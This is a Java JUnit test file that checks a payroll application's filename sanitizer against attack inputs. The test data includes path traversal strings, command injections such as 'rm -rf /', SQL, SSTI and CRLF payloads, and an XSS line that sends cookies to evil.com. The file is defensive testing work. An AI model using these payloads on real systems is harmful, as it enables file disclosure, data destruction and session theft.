package com.capspay.controller.gtn;

import com.capspay.utils.SecurityUtils;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import static org.junit.jupiter.api.Assertions.*;


@DisplayName("GtnController Security Integration Tests")
class GtnControllerSecurityTest {

    // ========== SecurityUtils Integration Tests ==========

    @Test
    @DisplayName("Should sanitize valid report names")
    void testSanitizeValidReportName() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("batch_report.pdf");
            assertEquals("batch_report.pdf", result);
        });
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "../../etc/passwd",
            "..\\windows\\system32",
            "%2e%2e%2fpasswd",
            "report..;/secret",
            "....//config"
    })
    @DisplayName("Should reject malicious report names")
    void testRejectMaliciousReportNames(String maliciousName) {
        SecurityException exception = assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(maliciousName)
        );
        assertTrue(exception.getMessage().contains("Path traversal"));
    }

    @Test
    @DisplayName("Should sanitize valid invoice group IDs")
    void testSanitizeValidInvoiceGroupId() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("12345");
            assertEquals("12345", result);
        });
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "../123",
            "123;/etc",
            "123%2e%2e",
    })
    @DisplayName("Should reject malicious invoice group IDs")
    void testRejectMaliciousInvoiceGroupIds(String maliciousId) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(maliciousId)
        );
    }

    @Test
    @DisplayName("Should sanitize filenames for HTTP headers correctly")
    void testSanitizeForHeaders() {
        String result = SecurityUtils.sanitizeFileNameForHeader("my report.pdf");
        assertEquals("my_report.pdf", result);

        // Should not contain dangerous characters
        assertFalse(result.contains(" "));
        assertFalse(result.contains("\r"));
        assertFalse(result.contains("\n"));
    }

    @Test
    @DisplayName("Should handle null report names gracefully")
    void testHandleNullReportName() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(null)
        );
    }

    @Test
    @DisplayName("Should handle empty report names gracefully")
    void testHandleEmptyReportName() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("")
        );
    }

    @Test
    @DisplayName("Should prevent header injection attacks")
    void testPreventHeaderInjection() {
        String maliciousFilename = "report\r\nX-Evil: attack";
        String sanitized = SecurityUtils.sanitizeFileNameForHeader(maliciousFilename);

        // Should replace dangerous characters
        assertFalse(sanitized.contains("\r"));
        assertFalse(sanitized.contains("\n"));
        assertFalse(sanitized.contains(":"));
    }

    @Test
    @DisplayName("Should handle hidden files correctly")
    void testHandleHiddenFiles() {
        String result = SecurityUtils.sanitizeFileNameForHeader(".htaccess");
        assertEquals("file.htaccess", result);
        assertFalse(result.startsWith("."));
    }

    @Test
    @DisplayName("Should truncate long filenames for headers")
    void testTruncateLongFilenames() {
        StringBuilder longName = new StringBuilder(300);
        for (int i = 0; i < 300; i++) {
            longName.append("a");
        }
        longName.append(".pdf");

        String result = SecurityUtils.sanitizeFileNameForHeader(longName.toString());
        assertTrue(result.length() <= 200);
        assertTrue(result.endsWith(".pdf"));
    }

    @Test
    @DisplayName("Should provide default filename for null input")
    void testDefaultFilenameForNull() {
        String result = SecurityUtils.sanitizeFileNameForHeader(null);
        assertEquals("download", result);
    }

    @Test
    @DisplayName("Should provide default filename for empty input")
    void testDefaultFilenameForEmpty() {
        String result = SecurityUtils.sanitizeFileNameForHeader("");
        assertEquals("download", result);
    }

    // ========== Path Traversal Prevention Tests ==========

    @ParameterizedTest
    @ValueSource(strings = {
            "Batch Entry Audit",
            "Client Batch Entry Audit",
            "Pre Invoice Audit",
            "Invoice Report",
            "report_2024.pdf"
    })
    @DisplayName("Should allow legitimate report names")
    void testAllowLegitimateReportNames(String reportName) {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(reportName);
            assertEquals(reportName, result);
        });
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "../",
            "..\\",
            "./../",
            ".\\..\\",
            "....//",
            "....\\\\",
            "/../",
            "\\..\\",
            "%2e%2e",
            "%2e%2e%2f",
            "%252e%252e",
            "%c0%ae%c0%ae",
            "..%00",
            "../%00",
            "..;",
            "..;/"
    })
    @DisplayName("Should block all known path traversal patterns")
    void testBlockAllPathTraversalPatterns(String pattern) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("file" + pattern + "passwd")
        );
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "file<script>.pdf",
            "file>output.txt",
            "file|command.exe",
            "file&rm.sh",
            "file$var.txt",
            "file`cmd`.txt"
    })
    @DisplayName("Should block filenames with dangerous special characters")
    void testBlockDangerousCharacters(String filename) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(filename)
        );
    }

    // ========== Realistic Scenarios ==========

    @Test
    @DisplayName("Should handle realistic invoice group ID conversion")
    void testRealisticInvoiceGroupId() {
        Integer invoiceGroupId = 12345;
        assertDoesNotThrow(() -> {
            String sanitized = SecurityUtils.sanitizeFileName(invoiceGroupId.toString());
            Integer parsed = Integer.parseInt(sanitized);
            assertEquals(invoiceGroupId, parsed);
        });
    }

    @Test
    @DisplayName("Should handle realistic long invoice group ID conversion")
    void testRealisticLongInvoiceGroupId() {
        Long invoiceGroupId = 123456789L;
        assertDoesNotThrow(() -> {
            String sanitized = SecurityUtils.sanitizeFileName(invoiceGroupId.toString());
            Long parsed = Long.parseLong(sanitized);
            assertEquals(invoiceGroupId, parsed);
        });
    }

    @Test
    @DisplayName("Should handle PDF file downloads")
    void testPdfFileDownload() {
        String filename = "invoice_report_2024.pdf";
        assertDoesNotThrow(() -> {
            String sanitized = SecurityUtils.sanitizeFileName(filename);
            assertEquals(filename, sanitized);

            String headerSafe = SecurityUtils.sanitizeFileNameForHeader(filename);
            assertNotNull(headerSafe);
            assertTrue(headerSafe.endsWith(".pdf"));
        });
    }

    @Test
    @DisplayName("Should handle CSV file downloads")
    void testCsvFileDownload() {
        String filename = "payroll_export_2024.csv";
        assertDoesNotThrow(() -> {
            String sanitized = SecurityUtils.sanitizeFileName(filename);
            assertEquals(filename, sanitized);

            String headerSafe = SecurityUtils.sanitizeFileNameForHeader(filename);
            assertNotNull(headerSafe);
            assertTrue(headerSafe.endsWith(".csv"));
        });
    }

    @Test
    @DisplayName("Should handle ZIP file downloads")
    void testZipFileDownload() {
        String filename = "batch_reports_2024.zip";
        assertDoesNotThrow(() -> {
            String sanitized = SecurityUtils.sanitizeFileName(filename);
            assertEquals(filename, sanitized);

            String headerSafe = SecurityUtils.sanitizeFileNameForHeader(filename);
            assertNotNull(headerSafe);
            assertTrue(headerSafe.endsWith(".zip"));
        });
    }

    @Test
    @DisplayName("Should handle filenames with spaces in headers")
    void testFilenameWithSpacesInHeader() {
        String filename = "my report file.pdf";
        String headerSafe = SecurityUtils.sanitizeFileNameForHeader(filename);

        // Spaces should be replaced with underscores for headers
        assertEquals("my_report_file.pdf", headerSafe);
    }

    @Test
    @DisplayName("Should handle filenames with special characters in headers")
    void testFilenameWithSpecialCharsInHeader() {
        String filename = "report@#$%.pdf";
        String headerSafe = SecurityUtils.sanitizeFileNameForHeader(filename);

        // Special chars should be replaced with underscores
        assertFalse(headerSafe.contains("@"));
        assertFalse(headerSafe.contains("#"));
        assertFalse(headerSafe.contains("$"));
        assertFalse(headerSafe.contains("%"));
        assertTrue(headerSafe.endsWith(".pdf"));
    }

    // ========== Edge Cases ==========

    @Test
    @DisplayName("Should handle whitespace trimming")
    void testWhitespaceTrimming() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("  report.pdf  ");
            assertEquals("report.pdf", result);
        });
    }

    @Test
    @DisplayName("Should handle filename with only extension")
    void testFilenameOnlyExtension() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(".pdf");
            assertEquals(".pdf", result);
        });
    }

    @Test
    @DisplayName("Should handle filename without extension")
    void testFilenameWithoutExtension() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("README");
            assertEquals("README", result);
        });
    }

    @Test
    @DisplayName("Should handle filename with multiple dots")
    void testFilenameWithMultipleDots() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("my.report.v2.pdf");
            assertEquals("my.report.v2.pdf", result);
        });
    }

    @Test
    @DisplayName("Should handle filename with parentheses")
    void testFilenameWithParentheses() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("report(final).pdf");
            assertEquals("report(final).pdf", result);
        });
    }

    @Test
    @DisplayName("Should handle filename with brackets")
    void testFilenameWithBrackets() {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName("report[v2].pdf");
            assertEquals("report[v2].pdf", result);
        });
    }

    // ========== Advanced Attack Scenarios ==========

    @ParameterizedTest
    @ValueSource(strings = {
            "report%2e%2e%2fconfig.pdf", // Encoded traversal in report name
            "%2e%2e/invoice.pdf", // Partial encoded traversal
            "batch%00entry.pdf", // Null byte in report name
            "report%252e%252eaudit.pdf", // Double encoded dots
    })
    @DisplayName("Should block encoded attacks in report names")
    void testEncodedAttacksInReportNames(String maliciousReportName) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(maliciousReportName)
        );
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "123%2e%2e", // Encoded traversal in ID
            "456../", // Traversal after valid ID
            "789%00", // Null byte in ID
            "%2e%2e123", // Traversal before ID
    })
    @DisplayName("Should block attacks in invoice group IDs")
    void testAttacksInInvoiceGroupIds(String maliciousId) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(maliciousId)
        );
    }

    @Test
    @DisplayName("Should handle report name with legitimate special characters")
    void testReportNameWithLegitimateChars() {
        String reportName = "Batch_Entry_Audit-2024.pdf";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(reportName);
            assertEquals(reportName, result);
        });
    }

    @Test
    @DisplayName("Should reject report name with XSS attempt")
    void testReportNameWithXSSAttempt() {
        String xssAttempt = "<script>alert(1)</script>.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(xssAttempt)
        );
    }

    @Test
    @DisplayName("Should reject report name with SQL injection attempt")
    void testReportNameWithSQLInjection() {
        String sqlInjection = "report';DROP TABLE users--.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(sqlInjection)
        );
    }

    @Test
    @DisplayName("Should reject report name with command injection attempt")
    void testReportNameWithCommandInjection() {
        String cmdInjection = "report|rm -rf.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(cmdInjection)
        );
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "invoice....//report.pdf", // Multiple dots with double slash
            "batch..;/audit.pdf", // Semicolon traversal
            "report.\\..\\config.pdf", // Windows traversal
            "file./../secret.pdf", // Current dir traversal
    })
    @DisplayName("Should block various traversal techniques in filenames")
    void testVariousTraversalTechniques(String maliciousFilename) {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(maliciousFilename)
        );
    }

    @Test
    @DisplayName("Should handle very long legitimate report name")
    void testVeryLongLegitimateReportName() {
        StringBuilder longName = new StringBuilder("Report_");
        for (int i = 0; i < 240; i++) {
            longName.append("A");
        }
        longName.append(".pdf");

        String tooLong = longName.toString();

        // sanitizeFileNameForHeader truncates BEFORE calling sanitizeFileName
        // So it will succeed by truncating to 255 chars first
        String headerResult = SecurityUtils.sanitizeFileNameForHeader(tooLong);
        assertNotNull(headerResult);
        assertTrue(headerResult.length() <= 200);
        assertTrue(headerResult.endsWith(".pdf"));

        // But if we try to use sanitizeFileName directly on the long name, it should fail
        String veryLongName = longName.toString() + longName.toString(); // Over 500 chars
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(veryLongName)
        );
    }

    @Test
    @DisplayName("Should handle report name with Unicode characters")
    void testReportNameWithUnicode() {
        String unicodeReport = "Informe_Español_2024.pdf";
        // Should fail because ñ is not in allowed charset
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(unicodeReport)
        );
    }

    @Test
    @DisplayName("Should handle filename for header with CRLF injection attempt")
    void testHeaderFilenameWithCRLFInjection() {
        String crlfInjection = "report\r\nContent-Type: text/html\r\n\r\n<script>alert(1)</script>";
        String result = SecurityUtils.sanitizeFileNameForHeader(crlfInjection);

        // Should sanitize all dangerous chars
        assertFalse(result.contains("\r"));
        assertFalse(result.contains("\n"));
        assertFalse(result.contains("<"));
        assertFalse(result.contains(">"));
    }

    @Test
    @DisplayName("Should handle filename for header with path traversal")
    void testHeaderFilenameWithPathTraversal() {
        String traversal = "../../etc/passwd";
        String result = SecurityUtils.sanitizeFileNameForHeader(traversal);

        // Should return default due to security violation
        assertEquals("download", result);
    }

    @Test
    @DisplayName("Should handle mixed encoding attack in header filename")
    void testHeaderFilenameMixedEncoding() {
        String mixed = "file%2e%2e%2f%2e%2e.pdf";
        String result = SecurityUtils.sanitizeFileNameForHeader(mixed);

        // The cleaning process replaces % with _, making it safe but not "download"
        // It becomes "file_2e_2e_2f_2e_2e.pdf" which is safe
        assertNotNull(result);
        assertFalse(result.contains("%"));
        assertTrue(result.endsWith(".pdf"));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "invoice 2024.pdf", // Space
            "batch-entry.pdf", // Hyphen
            "report_final.pdf", // Underscore
            "audit(v2).pdf", // Parentheses
            "data[2024].pdf", // Brackets
    })
    @DisplayName("Should allow legitimate filenames with safe special characters")
    void testLegitimateFilenamesWithSafeChars(String legitimateFilename) {
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(legitimateFilename);
            assertEquals(legitimateFilename, result);
        });
    }

    @Test
    @DisplayName("Should handle chained path traversal in report name")
    void testChainedPathTraversal() {
        String chained = "../../../../../../etc/passwd";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(chained)
        );
    }

    @Test
    @DisplayName("Should handle Windows absolute path in report name")
    void testWindowsAbsolutePath() {
        String winPath = "C:\\Windows\\System32\\config.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(winPath)
        );
    }

    @Test
    @DisplayName("Should handle Unix absolute path in report name")
    void testUnixAbsolutePath() {
        String unixPath = "/etc/passwd";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(unixPath)
        );
    }

    @Test
    @DisplayName("Should handle double extension attack")
    void testDoubleExtensionAttack() {
        String doubleExt = "image.pdf.php";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(doubleExt);
            assertEquals(doubleExt, result);
        });
    }

    @Test
    @DisplayName("Should handle case sensitivity bypass attempt")
    void testCaseSensitivityBypass() {
        String upperCase = "../REPORT.PDF";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(upperCase)
        );
    }

    @Test
    @DisplayName("Should handle mixed case encoding bypass")
    void testMixedCaseEncodingBypass() {
        String mixedCase = "%2E%2e%2F";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(mixedCase)
        );
    }

    @Test
    @DisplayName("Should reject filename with pipe character")
    void testFilenameWithPipe() {
        String pipe = "report|cmd.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(pipe)
        );
    }

    @Test
    @DisplayName("Should reject filename with ampersand")
    void testFilenameWithAmpersand() {
        String ampersand = "report&command.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(ampersand)
        );
    }

    @Test
    @DisplayName("Should reject filename with semicolon command separator")
    void testFilenameWithSemicolonCommand() {
        String semicolon = "report;ls.pdf";
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(semicolon)
        );
    }

    @Test
    @DisplayName("Should handle filename with allowed numbers")
    void testFilenameWithNumbers() {
        String numbers = "report2024_v1.pdf";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(numbers);
            assertEquals(numbers, result);
        });
    }

    @Test
    @DisplayName("Should handle filename starting with number")
    void testFilenameStartingWithNumber() {
        String startNum = "2024_annual_report.pdf";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(startNum);
            assertEquals(startNum, result);
        });
    }

    @Test
    @DisplayName("Should handle realistic batch report filename")
    void testRealisticBatchReportFilename() {
        String realistic = "Batch_Entry_Audit_Client_12345_2024-01-19.pdf";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(realistic);
            assertEquals(realistic, result);
        });
    }

    @Test
    @DisplayName("Should sanitize header filename preserving extension during truncation")
    void testHeaderTruncationPreservesExtension() {
        StringBuilder longName = new StringBuilder();
        for (int i = 0; i < 250; i++) {
            longName.append("a");
        }
        longName.append(".pdf");

        String result = SecurityUtils.sanitizeFileNameForHeader(longName.toString());
        assertTrue(result.endsWith(".pdf"));
        assertTrue(result.length() <= 200);
    }

    @Test
    @DisplayName("Should handle empty invoice group ID")
    void testEmptyInvoiceGroupId() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("")
        );
    }

    @Test
    @DisplayName("Should handle whitespace-only invoice group ID")
    void testWhitespaceOnlyInvoiceGroupId() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("   ")
        );
    }

    @Test
    @DisplayName("Should handle invoice group ID with leading zeros")
    void testInvoiceGroupIdWithLeadingZeros() {
        String leadingZeros = "00012345";
        assertDoesNotThrow(() -> {
            String result = SecurityUtils.sanitizeFileName(leadingZeros);
            assertEquals(leadingZeros, result);
        });
    }

    // ========== NEGATIVE TESTS - Controller Level Security ==========

    @Test
    @DisplayName("NEGATIVE: Should reject report download with path traversal in name")
    void testNegativeReportDownloadPathTraversal() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("../../../application.properties")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch report with encoded attack")
    void testNegativeBatchReportEncodedAttack() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("%2e%2e%2f%2e%2e%2fweb.xml")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice ID with SQL injection")
    void testNegativeInvoiceIdSQLInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("123' OR '1'='1")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report name with XSS payload")
    void testNegativeReportNameXSSPayload() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("<script>alert('XSS')</script>")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch ID with command injection")
    void testNegativeBatchIdCommandInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("123; rm -rf /")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject client report with LDAP injection")
    void testNegativeClientReportLDAPInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("*)(objectClass=*")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject audit report with XML injection")
    void testNegativeAuditReportXMLInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("<?xml version='1.0'?><!DOCTYPE foo>")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject timecard export with null byte")
    void testNegativeTimecardExportNullByte() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("timecard.csv\0.exe")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject empty report name")
    void testNegativeEmptyReportName() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report name with only whitespace")
    void testNegativeWhitespaceOnlyReportName() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("    ")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject null report name")
    void testNegativeNullReportName() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(null)
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice group with directory separator")
    void testNegativeInvoiceGroupDirectorySeparator() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("123/456")
        );

        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("123\\456")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch name with unicode tricks")
    void testNegativeBatchNameUnicodeTricks() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("batch\u202Eexe.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report with homoglyph attack")
    void testNegativeReportHomoglyphAttack() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("bаtch_report.pdf") // Cyrillic 'а'
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject payroll report with template injection")
    void testNegativePayrollReportTemplateInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("payroll_{{7*7}}.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject client export with SSTI")
    void testNegativeClientExportSSTI() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("clients_${7*7}.csv")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice with NoSQL injection")
    void testNegativeInvoiceNoSQLInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("{\"$gt\": \"\"}")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject filename with polyglot attempt")
    void testNegativePolyglotFilename() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("GIF89a<!--<script>")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report with email injection")
    void testNegativeReportEmailInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("report\r\nBcc: hacker@evil.com")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch with CRLF injection")
    void testNegativeBatchCRLFInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("batch\r\nX-Evil: true")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject extremely long report name")
    void testNegativeExtremelyLongReportName() {
        StringBuilder longName = new StringBuilder("Report_");
        for (int i = 0; i < 1000; i++) {
            longName.append("A");
        }

        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(longName.toString())
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice ID with format string attack")
    void testNegativeInvoiceIdFormatString() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("%n%n%n%n%n")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject client report with hex encoding")
    void testNegativeClientReportHexEncoding() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("\\x2e\\x2e\\x2fpasswd")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch with octal encoding")
    void testNegativeBatchOctalEncoding() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("\\056\\056\\057etc")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject timecard with control characters")
    void testNegativeTimecardControlCharacters() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("timecard\u0001\u0002.csv")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject payroll with zero-width characters")
    void testNegativePayrollZeroWidthChars() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("payroll\u200B\u200C.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject audit with YAML injection")
    void testNegativeAuditYAMLInjection() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("!!python/object:os.system")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report with double encoded traversal")
    void testNegativeDoubleEncodedTraversal() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("%252e%252e%252f%252e%252e%252f")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice with UTF-8 overlong encoding")
    void testNegativeInvoiceUTF8Overlong() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("%c0%ae%c0%ae%c0%af")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch with mixed encoding attack")
    void testNegativeBatchMixedEncoding() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("%2e%2e/%2e%2e/passwd")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report header with script injection")
    void testNegativeReportHeaderScriptInjection() {
        String malicious = "report<script>fetch('evil.com?c='+document.cookie)</script>.pdf";
        String result = SecurityUtils.sanitizeFileNameForHeader(malicious);

        // Should be sanitized or return default
        assertFalse(result.contains("<script>"));
        assertFalse(result.contains("</script>"));
    }

    @Test
    @DisplayName("NEGATIVE: Should reject header with HTTP response splitting")
    void testNegativeHeaderHTTPResponseSplitting() {
        String malicious = "file\r\n\r\n<html><body>Injected</body></html>";
        String result = SecurityUtils.sanitizeFileNameForHeader(malicious);

        assertFalse(result.contains("\r\n\r\n"));
        assertFalse(result.contains("<html>"));
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch with internationalized domain name homograph")
    void testNegativeBatchIDNHomograph() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("раyroll.pdf") // Cyrillic characters
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice with combining characters attack")
    void testNegativeInvoiceCombiningCharacters() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("invoice\u0301\u0302\u0303.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report with bidirectional text attack")
    void testNegativeReportBidirectionalText() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("report\u202D\u202Emalicious.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject filename with shell metacharacters")
    void testNegativeShellMetacharacters() {
        String[] metacharacters = {"|", "&", ";", "$", "`", "<", ">", "!", "{", "}"};

        for (String meta : metacharacters) {
            assertThrows(SecurityException.class, () ->
                SecurityUtils.sanitizeFileName("file" + meta + "test.pdf"),
                "Should reject filename with metacharacter: " + meta
            );
        }
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch entry with Windows reserved names")
    void testNegativeWindowsReservedNamesInPath() {
        // While CON alone is allowed, CON with path separator should be rejected
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("../CON/file.txt")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject timecard with symlink traversal")
    void testNegativeTimecardSymlinkTraversal() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("../../../../../../var/www/html")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject payroll with multiple path separators")
    void testNegativePayrollMultiplePathSeparators() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("payroll////report.pdf")
        );

        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("payroll\\\\\\\\report.pdf")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject client export with mixed path separators")
    void testNegativeClientExportMixedSeparators() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("clients\\../etc/passwd")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject audit with spaces in traversal")
    void testNegativeAuditSpacesInTraversal() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName(".. / .. /passwd")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject invoice with hidden file attempt")
    void testNegativeInvoiceHiddenFileAttempt() {
        // Hidden files starting with . followed by path traversal
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("./../etc/passwd")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject report with case variation bypass")
    void testNegativeReportCaseVariationBypass() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("..\\..\\WINDOWS\\system32")
        );
    }

    @Test
    @DisplayName("NEGATIVE: Should reject batch with quoted traversal")
    void testNegativeBatchQuotedTraversal() {
        assertThrows(SecurityException.class, () ->
            SecurityUtils.sanitizeFileName("'../../etc/passwd'")
        );
    }
}


